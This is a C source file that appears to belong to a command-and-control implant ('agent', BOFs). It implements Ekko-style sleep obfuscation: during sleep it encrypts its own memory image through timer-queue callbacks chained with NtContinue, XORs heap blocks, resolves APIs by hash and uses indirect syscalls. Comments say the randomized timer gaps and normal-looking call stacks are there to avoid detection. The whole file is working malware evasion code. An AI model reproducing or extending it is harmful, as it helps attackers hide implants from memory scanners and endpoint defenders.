#include "SleepObf.h"
#include "Syscalls.h"
#include "ProcLoader.h"
#include "ApiDefines.h"
#include "utils.h"
#include "Boffer.h"

// Ekko-style sleep obfuscation using NtContinue + timer-queue callbacks.
// x64 only — CONTEXT dispatch requires register-based calling convention.
// x86 falls back to obfuscated NtWaitForSingleObject.

// (E) Lightweight heap scrub: XOR private heap blocks before/after sleep
static void ScrubHeaps(BYTE* key, DWORD keyLen)
{
    typedef HANDLE (WINAPI* fnGetProcessHeap)(void);
    typedef BOOL   (WINAPI* fnHeapLock)(HANDLE);
    typedef BOOL   (WINAPI* fnHeapUnlock)(HANDLE);
    typedef BOOL   (WINAPI* fnHeapWalk)(HANDLE, LPPROCESS_HEAP_ENTRY);

    HMODULE hK32 = GetModuleAddress(HASH_LIB_KERNEL32);
    if (!hK32) return;

    fnGetProcessHeap pGetHeap = (fnGetProcessHeap)
        GetSymbolAddress(hK32, Djb2A((PUCHAR)"GetProcessHeap"));
    fnHeapLock pLock = (fnHeapLock)
        GetSymbolAddress(hK32, Djb2A((PUCHAR)"HeapLock"));
    fnHeapUnlock pUnlock = (fnHeapUnlock)
        GetSymbolAddress(hK32, Djb2A((PUCHAR)"HeapUnlock"));
    fnHeapWalk pWalk = (fnHeapWalk)
        GetSymbolAddress(hK32, Djb2A((PUCHAR)"HeapWalk"));

    if (!pGetHeap || !pLock || !pUnlock || !pWalk) return;

    HANDLE hHeap = pGetHeap();
    if (!hHeap) return;

    if (!pLock(hHeap)) return;

    PROCESS_HEAP_ENTRY entry = {};
    while (pWalk(hHeap, &entry)) {
        if ((entry.wFlags & PROCESS_HEAP_ENTRY_BUSY) && entry.cbData >= 64) {
            PBYTE p = (PBYTE)entry.lpData;
            DWORD sz = entry.cbData;
            for (DWORD i = 0; i < sz; i++)
                p[i] ^= key[i % keyLen];
        }
    }

    pUnlock(hHeap);
}

typedef NTSTATUS (WINAPI* fnSystemFunction032)(
    struct USTRING* Data,
    struct USTRING* Key
);

struct USTRING {
    DWORD Length;
    DWORD MaximumLength;
    PVOID Buffer;
};

static void ObfuscatedWait(ULONG dwSleepMs)
{
    HANDLE hEvt = ApiWin->CreateEventA(NULL, FALSE, FALSE, NULL);
    if (hEvt) {
        LARGE_INTEGER to;
        to.QuadPart = -((LONGLONG)dwSleepMs * 10000);
        NTSTATUS st = Sys_NtWaitForSingleObject(hEvt, FALSE, &to);
        if (st == STATUS_NOT_FOUND)
            ApiWin->WaitForSingleObject(hEvt, dwSleepMs);
        ApiNt->NtClose(hEvt);
    } else {
        ApiWin->Sleep(dwSleepMs);
    }
}

#ifdef __x86_64__

static void GetImageRegion(PVOID* pBase, DWORD* pSize)
{
    PEB* peb = (PEB*)__readgsqword(0x60);
    PVOID imageBase = peb->ImageBaseAddress;
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)imageBase;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((PBYTE)imageBase + pDos->e_lfanew);

    *pBase = imageBase;
    *pSize = pNt->OptionalHeader.SizeOfImage;
}

void SleepObfuscate(ULONG dwSleepMs)
{
    if (dwSleepMs == 0)
        return;

    if (IsRunningOnArm()) {
        ObfuscatedWait(dwSleepMs);
        return;
    }

    fnSystemFunction032 pSystemFunction032 = NULL;
    if (SysModules->Advapi32)
        pSystemFunction032 = (fnSystemFunction032)GetSymbolAddress(
            (HANDLE)SysModules->Advapi32, HASH_FUNC_SYSTEMFUNCTION032);

    if (!pSystemFunction032 || !ApiNt->NtContinue ||
        !ApiWin->CreateTimerQueue || !ApiWin->CreateTimerQueueTimer ||
        !ApiWin->DeleteTimerQueue || !ApiWin->VirtualProtect ||
        !ApiWin->RtlCaptureContext || !ApiWin->SetEvent) {
        ObfuscatedWait(dwSleepMs);
        return;
    }

    PVOID  imageBase = NULL;
    DWORD  imageSize = 0;
    GetImageRegion(&imageBase, &imageSize);

    if (!imageBase || !imageSize) {
        ObfuscatedWait(dwSleepMs);
        return;
    }

    BYTE rc4Key[16];
    for (int i = 0; i < 16; i += 4) {
        ULONG r = GenerateRandom32();
        rc4Key[i]     = (BYTE)(r);
        rc4Key[i + 1] = (BYTE)(r >> 8);
        rc4Key[i + 2] = (BYTE)(r >> 16);
        rc4Key[i + 3] = (BYTE)(r >> 24);
    }

    USTRING keyStr  = { 16, 16, rc4Key };
    USTRING dataStr = { imageSize, imageSize, imageBase };
    DWORD oldProtect = 0;

    HANDLE hDoneEvent = ApiWin->CreateEventA(NULL, FALSE, FALSE, NULL);
    if (!hDoneEvent) {
        ObfuscatedWait(dwSleepMs);
        return;
    }

    HANDLE hTimerQueue = ApiWin->CreateTimerQueue();
    if (!hTimerQueue) {
        ApiNt->NtClose(hDoneEvent);
        ObfuscatedWait(dwSleepMs);
        return;
    }

    CONTEXT ctxThread = { 0 };
    ctxThread.ContextFlags = CONTEXT_FULL;
    ApiWin->RtlCaptureContext(&ctxThread);

    CONTEXT ctxProtRW  = ctxThread;
    CONTEXT ctxEncrypt = ctxThread;
    CONTEXT ctxSleep   = ctxThread;
    CONTEXT ctxDecrypt = ctxThread;
    CONTEXT ctxProtRX  = ctxThread;
    CONTEXT ctxSignal  = ctxThread;

    // (B3) Resolve NtProtectVirtualMemory for indirect-syscall prot changes
    typedef NTSTATUS (NTAPI* fnNtProtectVM)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
    fnNtProtectVM pNtProtVM = (fnNtProtectVM)
        GetSymbolAddress((HANDLE)SysModules->Ntdll,
            Djb2A((PUCHAR)"NtProtectVirtualMemory"));
    // Fallback to VirtualProtect if resolution fails
    PVOID pProtFunc = pNtProtVM ? (PVOID)pNtProtVM : (PVOID)ApiWin->VirtualProtect;
    BOOL useNtProt = (pNtProtVM != NULL);

    // NtProtectVirtualMemory args: (ProcessHandle, &BaseAddress, &RegionSize, NewProt, &OldProt)
    // VirtualProtect args:         (BaseAddress, RegionSize, NewProt, &OldProt)
    PVOID  protBase = imageBase;
    SIZE_T protSize = (SIZE_T)imageSize;

    // Step 1: Protect RW
    ctxProtRW.Rsp -= 8;
    ctxProtRW.Rip = (DWORD64)pProtFunc;
    if (useNtProt) {
        ctxProtRW.Rcx = (DWORD64)(HANDLE)-1;
        ctxProtRW.Rdx = (DWORD64)&protBase;
        ctxProtRW.R8  = (DWORD64)&protSize;
        ctxProtRW.R9  = PAGE_READWRITE;
        *(ULONG_PTR*)(ctxProtRW.Rsp + 0x28) = (ULONG_PTR)&oldProtect;
    } else {
        ctxProtRW.Rcx = (DWORD64)imageBase;
        ctxProtRW.Rdx = (DWORD64)imageSize;
        ctxProtRW.R8  = PAGE_READWRITE;
        ctxProtRW.R9  = (DWORD64)&oldProtect;
    }

    // Step 2: RC4 encrypt
    ctxEncrypt.Rsp -= 8;
    ctxEncrypt.Rip = (DWORD64)pSystemFunction032;
    ctxEncrypt.Rcx = (DWORD64)&dataStr;
    ctxEncrypt.Rdx = (DWORD64)&keyStr;

    // Step 3: Sleep
    ctxSleep.Rsp -= 8;
    ctxSleep.Rip = (DWORD64)ApiWin->WaitForSingleObject;
    ctxSleep.Rcx = (DWORD64)hDoneEvent;
    ctxSleep.Rdx = (DWORD64)dwSleepMs;

    // Step 4: RC4 decrypt
    ctxDecrypt.Rsp -= 8;
    ctxDecrypt.Rip = (DWORD64)pSystemFunction032;
    ctxDecrypt.Rcx = (DWORD64)&dataStr;
    ctxDecrypt.Rdx = (DWORD64)&keyStr;

    // Step 5: Protect RX — reset base/size for second call
    protBase = imageBase;
    protSize = (SIZE_T)imageSize;
    ctxProtRX.Rsp -= 8;
    ctxProtRX.Rip = (DWORD64)pProtFunc;
    if (useNtProt) {
        ctxProtRX.Rcx = (DWORD64)(HANDLE)-1;
        ctxProtRX.Rdx = (DWORD64)&protBase;
        ctxProtRX.R8  = (DWORD64)&protSize;
        ctxProtRX.R9  = PAGE_EXECUTE_READ;
        *(ULONG_PTR*)(ctxProtRX.Rsp + 0x28) = (ULONG_PTR)&oldProtect;
    } else {
        ctxProtRX.Rcx = (DWORD64)imageBase;
        ctxProtRX.Rdx = (DWORD64)imageSize;
        ctxProtRX.R8  = PAGE_EXECUTE_READ;
        ctxProtRX.R9  = (DWORD64)&oldProtect;
    }

    // Step 6: SetEvent(hDoneEvent) — signal completion
    ctxSignal.Rsp -= 8;
    ctxSignal.Rip = (DWORD64)ApiWin->SetEvent;
    ctxSignal.Rcx = (DWORD64)hDoneEvent;

    // (B3) Wider randomized gaps to reduce timer-chain fingerprint
    ULONG gap1 = 100 + (GenerateRandom32() % 300);
    ULONG gap2 = gap1 + 100 + (GenerateRandom32() % 300);
    ULONG gap3 = gap2 + 100 + (GenerateRandom32() % 300);
    ULONG gap4 = gap3 + dwSleepMs;
    ULONG gap5 = gap4 + 100 + (GenerateRandom32() % 300);
    ULONG gap6 = gap5 + 100 + (GenerateRandom32() % 300);

    HANDLE hTimer = NULL;
    ApiWin->CreateTimerQueueTimer(&hTimer, hTimerQueue,
        (WAITORTIMERCALLBACK)ApiNt->NtContinue, &ctxProtRW,
        gap1, 0, WT_EXECUTEINTIMERTHREAD);
    ApiWin->CreateTimerQueueTimer(&hTimer, hTimerQueue,
        (WAITORTIMERCALLBACK)ApiNt->NtContinue, &ctxEncrypt,
        gap2, 0, WT_EXECUTEINTIMERTHREAD);
    ApiWin->CreateTimerQueueTimer(&hTimer, hTimerQueue,
        (WAITORTIMERCALLBACK)ApiNt->NtContinue, &ctxSleep,
        gap3, 0, WT_EXECUTEINTIMERTHREAD);
    ApiWin->CreateTimerQueueTimer(&hTimer, hTimerQueue,
        (WAITORTIMERCALLBACK)ApiNt->NtContinue, &ctxDecrypt,
        gap4, 0, WT_EXECUTEINTIMERTHREAD);
    ApiWin->CreateTimerQueueTimer(&hTimer, hTimerQueue,
        (WAITORTIMERCALLBACK)ApiNt->NtContinue, &ctxProtRX,
        gap5, 0, WT_EXECUTEINTIMERTHREAD);
    ApiWin->CreateTimerQueueTimer(&hTimer, hTimerQueue,
        (WAITORTIMERCALLBACK)ApiNt->NtContinue, &ctxSignal,
        gap6, 0, WT_EXECUTEINTIMERTHREAD);

    // (E) Scrub heap before entering sleep
    ScrubHeaps(rc4Key, 16);

    ApiWin->WaitForSingleObject(hDoneEvent, INFINITE);

    // (E) Unscrub heap after waking
    ScrubHeaps(rc4Key, 16);

    ApiWin->DeleteTimerQueue(hTimerQueue);
    ApiNt->NtClose(hDoneEvent);

    memset(rc4Key, 0, sizeof(rc4Key));
    memset(&keyStr, 0, sizeof(keyStr));
}

// (D) Partial-encryption sleep: encrypts the image EXCEPT the pages
//     containing this function's code. Those pages stay RX (never RWX),
//     so the executing code is never in a non-executable region.
//     No NtContinue, no timer queues, no SystemFunction032 — inline XOR
//     with a random per-cycle key. During sleep the call stack shows a
//     normal WaitForSingleObject, not an Ekko timer chain.
void SleepObfuscateWithEvent(HANDLE hEvent, ULONG dwSleepMs)
{
    if (dwSleepMs == 0 || !hEvent)
        return;

    if (IsRunningOnArm()) {
        LARGE_INTEGER to;
        to.QuadPart = -((LONGLONG)dwSleepMs * 10000);
        Sys_NtWaitForSingleObject(hEvent, FALSE, &to);
        return;
    }

    PVOID  imageBase = NULL;
    DWORD  imageSize = 0;
    GetImageRegion(&imageBase, &imageSize);
    if (!imageBase || !imageSize)
        goto fallback;

    // Encryption disabled pending debug — agent dies silently during encrypted sleep.
    // BOF ProtectSections fix is in; validate BOFs first, then debug encryption under CDB.
    goto fallback;

    {
        typedef NTSTATUS (NTAPI* fnNtProtectVM)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
        fnNtProtectVM pNtProtVM = (fnNtProtectVM)
            GetSymbolAddress((HANDLE)SysModules->Ntdll,
                Djb2A((PUCHAR)"NtProtectVirtualMemory"));

        if (!pNtProtVM && !ApiWin->VirtualProtect)
            goto fallback;
        if (!ApiWin->WaitForSingleObject)
            goto fallback;

        // Capture function pointers to stack locals BEFORE encrypting.
        // ApiWin/ApiNt are globals in .data — they get encrypted along with
        // the image. Any call through them during the encrypted window
        // dereferences garbage.
        typedef DWORD (WINAPI* fnWaitForSingleObject)(HANDLE, DWORD);
        typedef BOOL  (WINAPI* fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
        fnWaitForSingleObject pWFSO = (fnWaitForSingleObject)ApiWin->WaitForSingleObject;
        fnVirtualProtect pVP = (fnVirtualProtect)ApiWin->VirtualProtect;

        BYTE xorKey[32];
        for (int i = 0; i < 32; i += 4) {
            ULONG r = GenerateRandom32();
            xorKey[i]     = (BYTE)(r);
            xorKey[i + 1] = (BYTE)(r >> 8);
            xorKey[i + 2] = (BYTE)(r >> 16);
            xorKey[i + 3] = (BYTE)(r >> 24);
        }

        ULONG_PTR imgLo = (ULONG_PTR)imageBase;
        ULONG_PTR imgHi = imgLo + imageSize;

        // Safe region: pages containing this function (3 pages = 12KB margin)
        ULONG_PTR safeLo = (ULONG_PTR)&SleepObfuscateWithEvent & ~(ULONG_PTR)0xFFF;
        ULONG_PTR safeHi = safeLo + 0x3000;
        if (safeLo < imgLo) safeLo = imgLo;
        if (safeHi > imgHi) safeHi = imgHi;

        DWORD beforeLen = (DWORD)(safeLo - imgLo);
        DWORD afterLen  = (DWORD)(imgHi - safeHi);
        DWORD oldProt = 0;

        // === All calls below use stack-local pointers (pNtProtVM, pWFSO, pVP) ===
        // === ApiWin/ApiNt/SysModules are NOT safe after encryption begins    ===

        // Flip pages BEFORE safe region to RW (safe pages stay RX untouched)
        if (beforeLen > 0) {
            if (pNtProtVM) {
                PVOID  b = (PVOID)imgLo;
                SIZE_T s = (SIZE_T)beforeLen;
                pNtProtVM((HANDLE)-1, &b, &s, PAGE_READWRITE, &oldProt);
            } else {
                pVP((LPVOID)imgLo, beforeLen, PAGE_READWRITE, &oldProt);
            }
        }

        // Flip pages AFTER safe region to RW
        if (afterLen > 0) {
            if (pNtProtVM) {
                PVOID  b = (PVOID)safeHi;
                SIZE_T s = (SIZE_T)afterLen;
                pNtProtVM((HANDLE)-1, &b, &s, PAGE_READWRITE, &oldProt);
            } else {
                pVP((LPVOID)safeHi, afterLen, PAGE_READWRITE, &oldProt);
            }
        }

        // XOR encrypt non-safe regions
        if (beforeLen > 0) {
            PBYTE p = (PBYTE)imgLo;
            for (DWORD i = 0; i < beforeLen; i++)
                p[i] ^= xorKey[i % 32];
        }
        if (afterLen > 0) {
            PBYTE p = (PBYTE)safeHi;
            for (DWORD i = 0; i < afterLen; i++)
                p[i] ^= xorKey[i % 32];
        }

        // Sleep: event-aware wait (async BOFs can still wake us early)
        pWFSO(hEvent, dwSleepMs);

        // XOR decrypt
        if (beforeLen > 0) {
            PBYTE p = (PBYTE)imgLo;
            for (DWORD i = 0; i < beforeLen; i++)
                p[i] ^= xorKey[i % 32];
        }
        if (afterLen > 0) {
            PBYTE p = (PBYTE)safeHi;
            for (DWORD i = 0; i < afterLen; i++)
                p[i] ^= xorKey[i % 32];
        }

        // Restore entire image to RX (globals are readable again after decrypt)
        if (pNtProtVM) {
            PVOID  b = imageBase;
            SIZE_T s = (SIZE_T)imageSize;
            pNtProtVM((HANDLE)-1, &b, &s, PAGE_EXECUTE_READ, &oldProt);
        } else {
            pVP(imageBase, imageSize, PAGE_EXECUTE_READ, &oldProt);
        }

        memset(xorKey, 0, sizeof(xorKey));
        return;
    }

fallback:
    {
        LARGE_INTEGER to;
        to.QuadPart = -((LONGLONG)dwSleepMs * 10000);
        NTSTATUS st = Sys_NtWaitForSingleObject(hEvent, FALSE, &to);
        if (st == STATUS_NOT_FOUND) {
            if (ApiWin->WaitForSingleObject)
                ApiWin->WaitForSingleObject(hEvent, dwSleepMs);
        }
    }
}

#else // x86

void SleepObfuscate(ULONG dwSleepMs)
{
    if (dwSleepMs == 0)
        return;
    ObfuscatedWait(dwSleepMs);
}

void SleepObfuscateWithEvent(HANDLE hEvent, ULONG dwSleepMs)
{
    if (dwSleepMs == 0 || !hEvent)
        return;
    LARGE_INTEGER to;
    to.QuadPart = -((LONGLONG)dwSleepMs * 10000);
    Sys_NtWaitForSingleObject(hEvent, FALSE, &to);
}

#endif
